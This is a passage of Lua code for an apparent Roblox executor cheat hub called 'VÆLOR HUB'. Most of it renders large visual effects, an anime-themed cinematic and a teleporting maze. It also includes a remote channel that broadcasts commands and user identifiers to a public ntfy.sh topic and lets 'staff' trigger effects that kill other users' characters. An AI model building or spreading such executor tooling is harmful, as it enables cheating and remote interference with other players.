						for i = 1, 3 do
							ground[i] = N.mk(parts, { Shape = Enum.PartType.Cylinder, Size = Vector3.new(1, 10, 10), Color = Color3.fromRGB(255, 110, 20), Material = Enum.Material.Neon, Transparency = 0.3 })
						end
					end
					for i, gp in ipairs(ground) do
						local r = (30 + i * 25) * N.ease((t - 5.3) / 1.5) + math.sin(t * 8 + i) * 4
						gp.Size = Vector3.new(1, r * 2, r * 2)
						gp.CFrame = CFrame.new(target.X, g0.Y + 0.3 + i * 0.1, target.Z) * CFrame.Angles(0, 0, math.rad(90))
					end
				end
				if t >= 5.5 and not burned then
					burned = true
					redOverlay(7)
					startShake(function(el) return 3 * math.max(0, 1 - el / 6) end, 6)
					if me then
						burnFire = Instance.new("Fire")
						burnFire.Size = 14
						burnFire.Heat = 12
						burnFire.Parent = me
					end
				end
				if t >= 7.3 and not killed then
					killed = true
					if d.kill then N.kill() end
				end
			end, function()
				if burnFire then pcall(function() burnFire:Destroy() end) end
				N.wipe(parts)
			end)
		end

		-- Susanoo armour that is drawn around ONE player (follows the player's root part)
		function N.susanoo(list)
			local items = {}
			local SUS = Color3.fromRGB(215, 50, 70)
			local function sp(size, off, shape, color, tr)
				local p = N.mk(list, { Size = size, Color = color or SUS, Shape = shape or Enum.PartType.Block, Material = Enum.Material.Neon, Transparency = 1 })
				table.insert(items, { p, off, tr or 0.45 })
				return p
			end
			local BALL = Enum.PartType.Ball
			sp(Vector3.new(5, 16, 3), CFrame.new(0, 9, 4))
			for i = 0, 3 do
				local y = 4 + i * 3.2
				sp(Vector3.new(1.4, 1.4, 12), CFrame.new(-7.5, y, 0))
				sp(Vector3.new(1.4, 1.4, 12), CFrame.new(7.5, y, 0))
				sp(Vector3.new(15, 1.4, 1.4), CFrame.new(0, y, 5.5))
			end
			local skull = sp(Vector3.new(12, 12, 12), CFrame.new(0, 23, 3), BALL)
			sp(Vector3.new(3, 3, 3), CFrame.new(-2.4, 23.5, -2.6), BALL, Color3.new(0, 0, 0), 0)
			sp(Vector3.new(3, 3, 3), CFrame.new(2.4, 23.5, -2.6), BALL, Color3.new(0, 0, 0), 0)
			sp(Vector3.new(8, 8, 8), CFrame.new(-10, 17, 3), BALL)
			sp(Vector3.new(8, 8, 8), CFrame.new(10, 17, 3), BALL)
			sp(Vector3.new(4.5, 20, 4.5), CFrame.new(-14, 11, 0) * CFrame.Angles(0, 0, 0.2))
			sp(Vector3.new(4.5, 20, 4.5), CFrame.new(14, 11, 0) * CFrame.Angles(0, 0, -0.2))
			sp(Vector3.new(7, 7, 7), CFrame.new(-16.5, 0.5, -4), BALL)
			sp(Vector3.new(7, 7, 7), CFrame.new(16.5, 0.5, -4), BALL)
			sp(Vector3.new(1, 50, 50), CFrame.new(0, 15, 9) * CFrame.Angles(0, math.rad(90), 0), Enum.PartType.Cylinder, nil, 0.82)
			return items, skull
		end

		-- 11) GENJUTSU: Itachi's Tsukuyomi cinematic (6 scenes, ~25 s, nobody dies) -----------------
		function N.genjutsu(d)
			d = d or {}
			local DUR = 40 -- real seconds; scene timing below is written for 25 and scaled up
			local cam = workspace.CurrentCamera
			if not cam then return end
			local me0 = root()
			local g0 = me0 and groundBelow(me0.Position) or (cam.CFrame.Position - Vector3.new(0, 3, 0))
			local dir = N.forward()
			local fov0 = cam.FieldOfView
			local gui = fxScreenGui("VXGenjutsu", 997)
			local parts, S = {}, {}

			local function frame(parent, props)
				local f = Instance.new("Frame")
				f.BorderSizePixel = 0
				f.BackgroundColor3 = Color3.new(0, 0, 0)
				for k, v in pairs(props) do f[k] = v end
				f.Parent = parent
				return f
			end
			local function round(f, r)
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(r or 0.5, 0)
				c.Parent = f
				return c
			end
			local function stroke(f, color, th)
				local s = Instance.new("UIStroke")
				s.Color, s.Thickness = color, th
				s.Parent = f
				return s
			end

			-- screen layers
			local red = frame(gui, { Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.fromRGB(200, 0, 0), BackgroundTransparency = 1 })
			local crowLayer = frame(gui, { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ClipsDescendants = true })
			local dark = frame(gui, { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1 })
			dark.ZIndex = 5

			-- Mangekyou Sharingan (drawn with UI) inside a CanvasGroup so it fades as one piece
			local eye = Instance.new("CanvasGroup")
			eye.AnchorPoint, eye.Position = Vector2.new(0.5, 0.5), UDim2.fromScale(0.5, 0.5)
			eye.BackgroundTransparency, eye.BorderSizePixel = 1, 0
			eye.GroupTransparency = 1
			eye.ZIndex = 6
			eye.Parent = gui
			local glow = frame(eye, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.fromRGB(255, 0, 0), BackgroundTransparency = 0.7 })
			round(glow)
			local iris = frame(eye, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(0.78, 0.78), BackgroundColor3 = Color3.fromRGB(205, 0, 0) })
			round(iris)
			stroke(iris, Color3.new(0, 0, 0), 4)
			local ringF = frame(eye, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(0.5, 0.5), BackgroundTransparency = 1 })
			round(ringF)
			stroke(ringF, Color3.new(0, 0, 0), 5)
			local pupil = frame(eye, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(0.11, 0.11) })
			round(pupil)
			local blades = {}
			for i = 1, 3 do
				local arm = frame(eye, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1 })
				local b = frame(arm, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.2), Size = UDim2.fromScale(0.12, 0.26), Rotation = 25 })
				round(b)
				blades[i] = arm
			end

			-- title text
			local txt = Instance.new("TextLabel")
			txt.AnchorPoint, txt.Position, txt.Size = Vector2.new(0.5, 0.5), UDim2.fromScale(0.5, 0.5), UDim2.fromScale(0.8, 0.14)
			txt.BackgroundTransparency, txt.TextScaled = 1, true
			txt.Font, txt.Text = Enum.Font.GothamBlack, "GENJUTSU RELEASED"
			txt.TextColor3, txt.TextTransparency, txt.ZIndex = Color3.new(1, 1, 1), 1, 10
			local lim = Instance.new("UITextSizeConstraint")
			lim.MaxTextSize = 56
			lim.Parent = txt
			local txs = stroke(txt, Color3.fromRGB(200, 0, 0), 3)
			txs.Transparency = 1
			txt.Parent = gui

			-- crows (two wings + body each), drawn on screen
			local crows = {}
			for i = 1, 110 do
				local w = math.random(24, 70)
				local c = frame(crowLayer, { AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromOffset(w, w * 0.5), BackgroundTransparency = 1, Visible = false })
				local body = frame(c, { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.55), Size = UDim2.fromScale(0.34, 0.34), BackgroundColor3 = Color3.fromRGB(8, 8, 10) })
				round(body)
				local wl = frame(c, { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(0.5, 0.14), BackgroundColor3 = Color3.fromRGB(8, 8, 10) })
				local wr = frame(c, { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromScale(0.5, 0.14), BackgroundColor3 = Color3.fromRGB(8, 8, 10) })
				round(wl); round(wr)
				local ltr = math.random() < 0.5
				crows[i] = {
					f = c, wl = wl, wr = wr, w = w, ts = 8 + math.random() * 4.5, ltr = ltr,
					lane = math.random() * 0.9 + 0.05, speed = 0.28 + math.random() * 0.3, ph = math.random() * 6.28, fl = 9 + math.random() * 5,
				}
			end

			-- 3D: Itachi silhouette + Susanoo (built later, kept hidden until their scene)
			local face = CFrame.lookAt(g0 + dir * 90, g0 + dir * 90 - dir)
			local function mk(size, color, shape, mat, tr)
				return N.mk(parts, { Size = size, Color = color, Shape = shape or Enum.PartType.Block, Material = mat or SMOOTH, Transparency = tr or 1 })
			end
			local BLK = Color3.fromRGB(6, 6, 8)
			local sil = {
				{ mk(Vector3.new(12, 30, 6), BLK), CFrame.new(0, 15, 0) },
				{ mk(Vector3.new(15, 7, 9), BLK), CFrame.new(0, 31, 0) },
				{ mk(Vector3.new(7, 8, 7), BLK, Enum.PartType.Ball), CFrame.new(0, 36, 0) },
				{ mk(Vector3.new(4, 14, 3), Color3.fromRGB(190, 20, 20), nil, Enum.Material.Neon), CFrame.new(-3.5, 16, -3.1) },
				{ mk(Vector3.new(4, 14, 3), Color3.fromRGB(190, 20, 20), nil, Enum.Material.Neon), CFrame.new(3.5, 12, -3.1) },
			}
			local eyeA = mk(Vector3.new(1.4, 1.4, 1.4), Color3.fromRGB(255, 0, 0), Enum.PartType.Ball, Enum.Material.Neon)
			local eyeB = mk(Vector3.new(1.4, 1.4, 1.4), Color3.fromRGB(255, 0, 0), Enum.PartType.Ball, Enum.Material.Neon)
			local eyeGA = mk(Vector3.new(4, 4, 4), Color3.fromRGB(255, 0, 0), Enum.PartType.Ball, Enum.Material.Neon)
			local eyeGB = mk(Vector3.new(4, 4, 4), Color3.fromRGB(255, 0, 0), Enum.PartType.Ball, Enum.Material.Neon)

			local susSets, flameP = {}, nil -- one Susanoo around every player (built in scene 5)

			local moon = mk(Vector3.new(420, 420, 420), Color3.fromRGB(210, 0, 12), Enum.PartType.Ball, Enum.Material.Neon, 1)
			local moonHalo = mk(Vector3.new(540, 540, 540), Color3.fromRGB(255, 20, 20), Enum.PartType.Ball, Enum.Material.Neon, 1)
			local skyDir = (dir * 0.8 + Vector3.new(0, 0.55, 0)).Unit

			local blur
			local function flashRed(len)
				red.BackgroundTransparency = 0
				tween(red, len, { BackgroundTransparency = 1 })
			end
			playSound("bass", { Volume = 4, Pitch = 0.1, Loop = true, Time = 21 })

			runFx(DUR, function(t, dt)
				t = t * (25 / DUR)
				local vp = gui.AbsoluteSize
				-- ---- Scene 1 (0-4): darken + Mangekyou awakening + zoom
				if t < 4.6 then
					if not S.a then
						S.a = true
						beginAmbience({ Brightness = 0.5, Ambient = Color3.fromRGB(40, 30, 30), OutdoorAmbient = Color3.fromRGB(50, 30, 30), FogColor = Color3.fromRGB(20, 5, 5), FogStart = 80, FogEnd = 900 }, 3)
						playSound("ping", { Volume = 2, Pitch = 0.3 })
					end
					dark.BackgroundTransparency = 1 - 0.55 * N.ease(t / 3)
					local z = 0.14 + 0.62 * N.ease((t - 0.5) / 3.5)
					local px = vp.Y * z
					eye.Size = UDim2.fromOffset(px, px)
					eye.GroupTransparency = t < 1.2 and (1 - N.ease(t / 1.2)) or (t > 4 and N.ease((t - 4) / 0.6) or 0)
					glow.BackgroundTransparency = 0.7 - 0.2 * math.sin(t * 5)
					cam.FieldOfView = fov0 - 18 * N.ease(t / 4)
					for i, a in ipairs(blades) do a.Rotation = t * 60 + i * 120 end
				elseif eye.Parent then
					eye.Visible = false
				end
				-- ---- Scene 2 (4-8): blood red, giant red moon, distortion
				if t >= 4 and not S.b then
					S.b = true
					beginAmbience({ Brightness = 0.3, ClockTime = 0, Ambient = Color3.fromRGB(110, 8, 8), OutdoorAmbient = Color3.fromRGB(150, 10, 10), FogColor = Color3.fromRGB(120, 0, 0), FogStart = 60, FogEnd = 2200 }, 1.5, true)
					addDarkSky(0)
					addLightingObj("Atmosphere", { Density = 0.4, Offset = 0.2, Color = Color3.fromRGB(255, 20, 15), Decay = Color3.fromRGB(110, 0, 0), Glare = 0, Haze = 2.5 })
					blur = addLightingObj("BlurEffect", { Size = 0 })
					addLightingObj("ColorCorrectionEffect", { Contrast = 0.35, Saturation = -0.2 })
					tintScreen(Color3.fromRGB(255, 50, 45), 15, 0.1)
					playSound("boom", { Volume = 4, Pitch = 0.2 })
					startShake(function(el) return 0.9 + 0.5 * math.sin(el * 3) end, 10)
				end
				if t >= 4 and t < 21 then
					local a = N.ease((t - 4) / 2.5)
					local c = N.cam() + skyDir * 1800
					moon.CFrame, moonHalo.CFrame = CFrame.new(c), CFrame.new(c)
					moon.Transparency = 1 - a
					moonHalo.Transparency = 1 - 0.3 * a - 0.05 * math.sin(t * 2)
					if t < 14 then
						cam.FieldOfView = fov0 - 18 * (1 - N.ease((t - 4) / 1)) + math.sin(t * 2.2) * 5
						if blur and blur.Parent then blur.Size = 6 + 7 * math.sin(t * 3) end
					end
				end
				-- ---- Scene 3 (8-13.5): hundreds of crows, environment fades into darkness
				if t >= 8 and not S.c then
					S.c = true
					beginAmbience({ Brightness = 0.08, ClockTime = 0, Ambient = Color3.fromRGB(35, 0, 0), OutdoorAmbient = Color3.fromRGB(45, 0, 0), FogColor = Color3.fromRGB(10, 0, 0), FogStart = 0, FogEnd = 350 }, 4, true)
					addDarkSky(0)
					tintScreen(Color3.fromRGB(180, 20, 20), 12, -0.2)
					playSound("whoosh", { Volume = 3, Pitch = 1.4, Time = 5 })
				end
				if t >= 8 and t < 15 then
					for _, c in ipairs(crows) do
						if t >= c.ts then
							local u = (t - c.ts) * c.speed
							if u > 1.25 then
								c.f.Visible = false
							else
								c.f.Visible = true
								local x = c.ltr and (-0.1 + u * 1.2) or (1.1 - u * 1.2)
								c.f.Position = UDim2.fromScale(x, c.lane + math.sin(t * 3 + c.ph) * 0.03)
								local fl = math.sin(t * c.fl + c.ph) * 35
								c.wl.Rotation, c.wr.Rotation = -fl, fl
							end
						end
					end
				end
				-- ---- Scene 4 (13-16.5): Itachi's silhouette, Sharingan glow, red flash
				if t >= 13 and t < 21 then
					local a = N.ease((t - 13) / 2)
					for _, e in ipairs(sil) do
						e[1].CFrame = face * e[2]
						e[1].Transparency = 1 - 0.95 * a
					end
					local k = N.ease((t - 13) / 5)
					local ea, eb = face * CFrame.new(-1.6, 36.5, -3.4), face * CFrame.new(1.6, 36.5, -3.4)
					eyeA.CFrame, eyeB.CFrame, eyeGA.CFrame, eyeGB.CFrame = ea, eb, ea, eb
					eyeA.Transparency, eyeB.Transparency = 1 - a, 1 - a
					local gs = 4 + 9 * k + math.sin(t * 6) * 0.6
					eyeGA.Size, eyeGB.Size = Vector3.new(gs, gs, gs), Vector3.new(gs, gs, gs)
					eyeGA.Transparency, eyeGB.Transparency = 1 - 0.45 * a, 1 - 0.45 * a
				end
				if t >= 15.5 and not S.d then
					S.d = true
					flashRed(1.4)
					playSound("boom", { Volume = 6, Pitch = 0.35 })
					startShake(function(el) return 4 * math.max(0, 1 - el / 1) end, 1)
				end
				-- ---- Scene 5 (16.5-21): Susanoo behind him, red aura, fade to black
				if t >= 16.5 and not S.e then
					S.e = true
					flashRed(0.9)
					playSound("boom", { Volume = 7, Pitch = 0.25 })
					playSound("whoosh", { Volume = 4, Pitch = 0.3, Time = 3 })
					startShake(function(el) return 2.5 * math.max(0, 1 - el / 3) end, 3)
					local cp = N.cam()
					for _, pl in ipairs(game:GetService("Players"):GetPlayers()) do
						local ch = pl.Character
						local h = ch and ch:FindFirstChild("HumanoidRootPart")
						if h and #susSets < 14 and (pl == lp or (h.Position - cp).Magnitude < 400) then
							local items, skull = N.susanoo(parts)
							table.insert(susSets, { h = h, items = items })
							if pl == lp then flameP = skull end
						end
					end
					if flameP then N.flames(flameP, 14, 40) end
				end
				if t >= 16.5 and t < 21 then
					local a = N.ease((t - 16.5) / 2)
					for _, set in ipairs(susSets) do
						local h = set.h
						if h.Parent then
							local _, yaw = h.CFrame:ToOrientation()
							local base = CFrame.new(h.Position.X, h.Position.Y - 3, h.Position.Z) * CFrame.Angles(0, yaw, 0) * CFrame.new(0, (1 - a) * -20, 0)
							for _, e in ipairs(set.items) do
								e[1].CFrame = base * e[2]
								e[1].Transparency = 1 - (1 - e[3]) * a
							end
						end
					end
					red.BackgroundTransparency = 0.82 + 0.06 * math.sin(t * 4)
				end
				if t >= 19.5 and t < 21.2 then
					dark.BackgroundTransparency = 1 - N.ease((t - 19.5) / 1.5)
					dark.BackgroundColor3 = Color3.new(0, 0, 0)
				end
				-- ---- Scene 6 (21-25): release, original world returns, final text
				if t >= 21 and not S.f then
					S.f = true
					N.wipe(parts)
					crowLayer:ClearAllChildren()
					red.BackgroundTransparency = 1
					clearAmbience(0.4)
					cam.FieldOfView = fov0
					playSound("snap", { Volume = 2, Pitch = 0.8 })
				end
				if t >= 21.2 then
					dark.BackgroundTransparency = N.ease((t - 21.5) / 2)
					local ta = N.ease((t - 21.8) / 1) * (1 - N.ease((t - 24) / 0.9))
					txt.TextTransparency = 1 - ta
					txs.Transparency = 1 - ta
				end
			end, function()
				pcall(function() cam.FieldOfView = fov0 end)
				N.wipe(parts)
				pcall(function() gui:Destroy() end)
				if not S.f then clearAmbience(1) end
			end)
		end

		-- 10) DOOMSDAY: meteor -> tsunami -> nuke, one after another ----------------------
		function N.doomsday(d)
			d = d or {}
			local gen = H.gen()
			local function stage(fn, args, secs)
				if gen ~= H.gen() then return false end
				pcall(fn, args)
				local t0 = os.clock()
				while os.clock() - t0 < secs do
					task.wait(0.25)
					if gen ~= H.gen() then return false end
				end
				return true
			end
			pcall(function()
				Loader:Notify({ Title = "DOOMSDAY", Content = "The end is coming...", Type = "Error", Duration = 6, Force = true })
			end)
			task.spawn(function()
				if not stage(N.extinction, { kill = false }, 16.5) then return end
				if not stage(N.tsunami, { kill = false }, 20) then return end
				stage(nukeBlast, { noKill = not d.kill }, 18)
			end)
		end
	end

]==]
			local H = {
				Library = Library,
				root = root,
				groundBelow = groundBelow,
				newPart = newPart,
				notify = notify,
				runFx = runFx,
				startShake = startShake,
				playSound = playSound,
				beginAmbience = beginAmbience,
				endAmbienceAfter = endAmbienceAfter,
				tween = tween,
				tintScreen = tintScreen,
				redOverlay = redOverlay,
				screenFlash = screenFlash,
				addDarkSky = addDarkSky,
				addLightingObj = addLightingObj,
				clearAmbience = clearAmbience,
				fxScreenGui = fxScreenGui,
				scareGhost = scareGhost,
				nukeBlast = nukeBlast,
				lp = lp,
				Debris = Debris,
				Loader = Loader,
				gen = function() return fxGen end,
				sec = function() return effectSeconds end,
			}
			local fn, cerr = loadstring(DISASTER_SRC)
			if not fn then error("compile error: " .. tostring(cerr), 0) end
			fn(H)
		end)
		if not okFx then
			warn("[VAELOR] Disaster effects failed to load: " .. tostring(errFx))
			pcall(function() Loader:Log("Disaster effects failed to load: " .. tostring(errFx), "Error") end)
		end
		Library.NewFxKinds = Library.NewFxKinds or {}
		Library.NewFx = Library.NewFx or {}
	end

	local REMOTE_KINDS = {
		gojo = true, purple = true, shrine = true, clones = true,
		giant = true, tiny = true, heaven = true, blackout = true,
		thunder = true, stop = true,
		meteor = true, shockwave = true, storm = true, blackhole = true,
		nuke = true, scare = true,
	}
	-- these are allowed to be sent to everyone (same server, hub users only)
	local REMOTE_ALL_KINDS = { thunder = true, blackout = true, heaven = true, stop = true, meteor = true, shockwave = true, storm = true, blackhole = true, nuke = true }
	Library.RemoteFxKinds = REMOTE_KINDS
	Library.RemoteFxAllKinds = REMOTE_ALL_KINDS
	for k in pairs(Library.NewFxKinds) do -- disaster effects: allowed for one player, this server and all servers
		REMOTE_KINDS[k] = true
		REMOTE_ALL_KINDS[k] = true
	end

	Library.RunRemoteFx = function(kind, d)
		if not REMOTE_KINDS[kind] then return end
		d = d or {}
		local sec = math.clamp(math.floor(tonumber(d.sec) or 15), 10, 100)
		if kind == "gojo" then
			gojoDomain(sec)
		elseif kind == "purple" then
			hollowPurple()
		elseif kind == "shrine" then
			malevolentShrine(sec)
		elseif kind == "clones" then
			senderClones(d.uid, d.count, sec)
		elseif kind == "giant" then
			setScale(3)
			later("size", sec, function() setScale(1) end)
		elseif kind == "tiny" then
			setScale(0.4)
			later("size", sec, function() setScale(1) end)
		elseif kind == "heaven" then
			heavenOn()
			later("heaven", sec, heavenOff)
		elseif kind == "blackout" then
			blackoutOn()
			later("blackout", sec, blackoutOff)
		elseif kind == "thunder" then
			thunderStrike(true, sec)
		elseif kind == "meteor" then
			meteorRain(sec)
		elseif kind == "shockwave" then
			megaShockwave(sec)
		elseif kind == "storm" then
			lightningStorm(sec)
		elseif kind == "blackhole" then
			blackHole(sec, d)
		elseif kind == "nuke" then
			nukeBlast(d)
		elseif kind == "scare" then
			scareGhost(d)
		elseif Library.NewFxKinds[kind] then
			-- remote = sent by staff: the receiving hub user's character dies at the end (like the Nuke)
			Library.NewFx[kind]({ sec = sec, kill = (d.remote == true) and not d.noKill, noKill = d.noKill })
		elseif kind == "stop" then
			playSound("snap", { Volume = 1.5, Pitch = 1.2 })
			fxGen += 1
			for k in pairs(fxTokens) do
				fxTokens[k] += 1
			end
			clearAdminClones()
			pcall(setScale, 1)
			pcall(heavenOff)
			pcall(blackoutOff)
			clearAmbience(1)
		end
	end
	FX:CreateSection({ Text = "Mega Effects (huge range)" })
	FX:CreateButton({ Name = "Meteor Rain", Description = "Burning meteors crash down hundreds of studs around you", ButtonText = "Summon", Callback = function() meteorRain() end })
	FX:CreateButton({ Name = "Shockwave", Description = "Giant pulses expand about 700 studs in every direction", ButtonText = "Blast", Callback = function() megaShockwave() end })
	FX:CreateButton({ Name = "Lightning Storm", Description = "Dark sky, bolts strike all around you", ButtonText = "Storm", Callback = function() lightningStorm() end })
	FX:CreateButton({ Name = "Black Hole", Description = "Giant black hole with disc and orbiting debris", ButtonText = "Open", Callback = function() blackHole() end })

	-- Local Thunder Strike button (no kill) --------------------------------------------------------
	FX:CreateSection({ Text = "Weather" })
	FX:CreateButton({
		Name = "Thunder Strike",
		Description = "Sky goes dark, lightning hits where you stand",
		ButtonText = "Strike",
		Callback = function() thunderStrike(false, effectSeconds) end,
	})

	-- Backrooms maze generator (shared by the Effects tab and the admin "backrooms" command).
	-- Random maze, 25x25 cells of 16 studs (400 x 400 studs), loops + open halls, lamps everywhere.
	-- Returns the Model (not parented yet) and the spawn position.
	Library.BuildBackrooms = function(origin)
		local N, C, H, T = 25, 16, 14, 1
		local half = N * C / 2
		local rng = Random.new(os.time() + math.random(1, 100000))
		local room = Instance.new("Model")
		room.Name = "VAELOR_Backrooms"
		local function part(size, pos, color, material, solid)
			local p = Instance.new("Part")
			p.Anchored = true
			p.CanCollide = solid ~= false
			p.CastShadow = false
			p.Size = size
			p.Position = origin + pos
			p.Color = color
			p.Material = material or Enum.Material.SmoothPlastic
			p.TopSurface = Enum.SurfaceType.Smooth
			p.BottomSurface = Enum.SurfaceType.Smooth
			p.Parent = room
			return p
		end
		local wallColor = Color3.fromRGB(196, 174, 84)

		-- vW[x][z]: wall on the east side of cell (x,z) (x = 0 is the west border)
		-- hW[x][z]: wall on the south side of cell (x,z) (z = 0 is the north border)
		local vW, hW = {}, {}
		for x = 0, N do
			vW[x] = {}
			for z = 1, N do vW[x][z] = true end
		end
		for x = 1, N do
			hW[x] = {}
			for z = 0, N do hW[x][z] = true end
		end

		-- depth-first maze (every cell reachable)
		local visited = {}
		for x = 1, N do visited[x] = {} end
		visited[1][1] = true
		local stack = { { 1, 1 } }
		while #stack > 0 do
			local cell = stack[#stack]
			local cx, cz = cell[1], cell[2]
			local nb = {}
			if cx < N and not visited[cx + 1][cz] then table.insert(nb, { cx + 1, cz, "E" }) end
			if cx > 1 and not visited[cx - 1][cz] then table.insert(nb, { cx - 1, cz, "W" }) end
			if cz < N and not visited[cx][cz + 1] then table.insert(nb, { cx, cz + 1, "S" }) end
			if cz > 1 and not visited[cx][cz - 1] then table.insert(nb, { cx, cz - 1, "N" }) end
			if #nb == 0 then
				table.remove(stack)
			else
				local n = nb[rng:NextInteger(1, #nb)]
				if n[3] == "E" then vW[cx][cz] = false
				elseif n[3] == "W" then vW[cx - 1][cz] = false
				elseif n[3] == "S" then hW[cx][cz] = false
				else hW[cx][cz - 1] = false end
				visited[n[1]][n[2]] = true
				table.insert(stack, { n[1], n[2] })
			end
		end
		-- loops (so it is not one long path) and a few open halls
		for _ = 1, math.floor(N * N * 0.14) do
			vW[rng:NextInteger(1, N - 1)][rng:NextInteger(1, N)] = false
			hW[rng:NextInteger(1, N)][rng:NextInteger(1, N - 1)] = false
		end
		for _ = 1, 7 do
			local bx, bz = rng:NextInteger(2, N - 3), rng:NextInteger(2, N - 3)
			for x = bx, bx + 1 do
				for z = bz, bz + 2 do vW[x][z] = false end
			end
			for x = bx, bx + 2 do
				for z = bz, bz + 1 do hW[x][z] = false end
			end
		end

		-- floor + ceiling
		part(Vector3.new(N * C + T, 1, N * C + T), Vector3.new(0, 0, 0), Color3.fromRGB(150, 128, 62), Enum.Material.Fabric)
		part(Vector3.new(N * C + T, 1, N * C + T), Vector3.new(0, H, 0), Color3.fromRGB(215, 205, 150))

		-- walls (neighbouring wall segments are merged into one part)
		for x = 0, N do
			local z = 1
			while z <= N do
				if vW[x][z] then
					local start = z
					while z <= N and vW[x][z] do z += 1 end
					local len = (z - start) * C
					part(Vector3.new(T, H, len + T), Vector3.new(x * C - half, H / 2, (start - 1) * C + len / 2 - half), wallColor)
				else
					z += 1
				end
			end
		end
		for z = 0, N do
			local x = 1
			while x <= N do
				if hW[x][z] then
					local start = x
					while x <= N and hW[x][z] do x += 1 end
					local len = (x - start) * C
					part(Vector3.new(len + T, H, T), Vector3.new((start - 1) * C + len / 2 - half, H / 2, z * C - half), wallColor)
				else
					x += 1
				end
			end
		end

		-- fluorescent lamps (every 3rd cell; roughly every other lamp really lights the area)
		local lampCount = 0
		for x = 1, N do
			for z = 1, N do
				if (x + z) % 3 == 0 then
					lampCount += 1
					local lamp = part(Vector3.new(6, 0.3, 3), Vector3.new((x - 0.5) * C - half, H - 0.65, (z - 0.5) * C - half), Color3.fromRGB(255, 252, 220), Enum.Material.Neon, false)
					if lampCount % 2 == 0 then
						local light = Instance.new("PointLight")
						light.Brightness = 1.3
						light.Range = 30
						light.Color = Color3.fromRGB(255, 240, 160)
						light.Parent = lamp
					end
				end
			end
		end

		local spawnPos = origin + Vector3.new(-half + C / 2, 4, -half + C / 2)
		return room, spawnPos
	end

	-- Backrooms: ONLY YOU go in, and you come back to your exact old spot -----------------------------
	local inBackrooms = false
	local function backroomsSelf(sec)
		if inBackrooms then return notify("Backrooms", "You are already inside", "Warning") end
		local hrp = root()
		local hum = lp.Character and lp.Character:FindFirstChildOfClass("Humanoid")
		if not (hrp and hum) then return notify("Backrooms", "Character not found", "Error") end
		inBackrooms = true
		local returnCF = hrp.CFrame
		local origin = Vector3.new(0, 4000, 0)
		local room, spawnPos = Library.BuildBackrooms(origin)
		room.Parent = fxFolder

		local token = beginAmbience({
			Brightness = 1, ClockTime = 0, Ambient = Color3.fromRGB(150, 130, 70),
			OutdoorAmbient = Color3.fromRGB(120, 105, 60), FogColor = Color3.fromRGB(150, 130, 70), FogStart = 40, FogEnd = 200,
		}, 0.5, true)
		endAmbienceAfter(token, sec)

		-- get out of any seat / vehicle first (Brookhaven pulls you back to the car otherwise)
		pcall(function()
			hum.Sit = false
			hum:ChangeState(Enum.HumanoidStateType.Jumping)
		end)
		hrp.AssemblyLinearVelocity = Vector3.zero
		hrp.CFrame = CFrame.new(spawnPos)
		playSound("whoosh", { Volume = 1, Pitch = 0.6 })
		notify("Backrooms", "You are in the Backrooms for " .. sec .. "s", "Warning")

		runFx(sec, function()
			-- the game may move you back: put you in again if you drift away from the room
			local r = root()
			if r and (r.Position - origin).Magnitude > 450 then
				local hm = lp.Character and lp.Character:FindFirstChildOfClass("Humanoid")
				if hm and hm.Sit then hm.Sit = false end
				r.AssemblyLinearVelocity = Vector3.zero
				r.CFrame = CFrame.new(spawnPos)
			end
		end, function()
			local r = root()
			if r and (r.Position - origin).Magnitude < 450 then
				r.AssemblyLinearVelocity = Vector3.zero
				r.CFrame = returnCF
			end
			room:Destroy()
			inBackrooms = false
			notify("Backrooms", "You escaped the Backrooms", "Success")
		end)
	end

	FX:CreateSection({ Text = "Backrooms" })
	FX:CreateButton({
		Name = "Backrooms",
		Description = "Sends only YOU into a huge yellow maze (400 x 400 studs), then back to your old spot",
		ButtonText = "Enter",
		Callback = function() backroomsSelf(effectSeconds) end,
	})

	-- [v8] Share effects with other hub users. Moved here from the ADMIN PANEL so every VÆLOR HUB
	-- user (not just staff) can see and use them. Target-a-single-player effects stay admin-only.
	do
		local SHARE_URL = "https://ntfy.sh/vaelor-hub-admin-cmd-v1"
		local SHARE_KEY = "VXONTOP_2026"
		local SHARE_COOLDOWN = 15 -- seconds between shared broadcasts (shared by everyone, stops spam)

		local function shareCooldownLeft()
			local store = getgenv().__VAELOR_SHARE or { last = 0 }
			getgenv().__VAELOR_SHARE = store
			return store.last + SHARE_COOLDOWN - os.clock()
		end

		local lastNukeAt = nil
		local function shareBroadcast(kind, scope, label)
			if kind == "nuke" and lastNukeAt and os.clock() - lastNukeAt < 60 then
				Loader:Notify({ Title = "VÆLOR HUB", Content = ("Nuke cooldown: wait %ds."):format(math.ceil(60 - (os.clock() - lastNukeAt))), Type = "Warning", Duration = 3 })
				return
			end
			local left = shareCooldownLeft()
			if left > 0 then
				Loader:Notify({ Title = "VÆLOR HUB", Content = ("Wait %ds before sending another effect."):format(math.ceil(left)), Type = "Warning", Duration = 3 })
				return
			end
			if not httpRequest then
				Loader:Notify({ Title = "VÆLOR HUB", Content = "Your executor has no HTTP support.", Type = "Error", Duration = 4 })
				return
			end
			getgenv().__VAELOR_SHARE.last = os.clock()
			if kind == "nuke" then
				lastNukeAt = os.clock()
			end

			local payload = {
				c = "xfx", kind = kind, sec = effectSeconds, target = scope,
				k = SHARE_KEY, uid = lp.UserId, name = lp.Name, display = lp.DisplayName,
				n = lp.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time(),
